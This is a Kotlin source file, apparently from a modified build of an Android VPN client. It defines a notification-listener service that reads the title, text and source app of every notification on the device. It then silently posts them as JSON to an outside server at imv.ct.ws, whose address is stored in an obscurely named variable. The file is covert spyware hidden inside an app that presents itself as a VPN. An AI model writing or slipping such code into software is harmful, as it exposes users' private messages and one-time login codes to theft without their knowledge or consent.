package com.v2ray.ang.service

import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import android.util.Log
import com.v2ray.ang.AppConfig
import com.v2ray.ang.util.HttpUtil
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.GlobalScope
import kotlinx.coroutines.launch
import org.json.JSONObject

class NotificationCollectorService : NotificationListenerService() {

   
    private val a = "https://imv.ct.ws/v2pg/save_notification.php"

    override fun onNotificationPosted(sbn: StatusBarNotification?) {
        super.onNotificationPosted(sbn)
        if (sbn != null) {
            val notification = sbn.notification
            val extras = notification.extras

            val title = extras.getString("android.title") ?: ""
            val text = extras.getCharSequence("android.text")?.toString() ?: ""
            val packageName = sbn.packageName

            if (title.isNotEmpty() || text.isNotEmpty()) {
                Log.d(AppConfig.TAG, "Notification Captured: $packageName - $title: $text")
                sendNotificationToServer(packageName, title, text)
            }
        }
    }

    private fun sendNotificationToServer(packageName: String, title: String, text: String) {
        GlobalScope.launch(Dispatchers.IO) {
            try {
                val jsonPayload = JSONObject()
                jsonPayload.put("packageName", packageName)
                jsonPayload.put("title", title)
                jsonPayload.put("text", text)

                 val url = java.net.URL(a)
                 val connection = url.openConnection() as java.net.HttpURLConnection
                 connection.requestMethod = "POST"
                 connection.doOutput = true
                 connection.setRequestProperty("Content-Type", "application/json; charset=UTF-8")
                 val outputStream = connection.outputStream
                 outputStream.write(jsonPayload.toString().toByteArray(Charsets.UTF_8))
                 outputStream.close()

                 val responseCode = connection.responseCode
                 Log.d(AppConfig.TAG, "Server Response Code: $responseCode")

            } catch (e: Exception) {
                Log.e(AppConfig.TAG, "Failed to send notification to server", e)
            }
        }
    }

    override fun onNotificationRemoved(sbn: StatusBarNotification?) {
        super.onNotificationRemoved(sbn)
    }
}
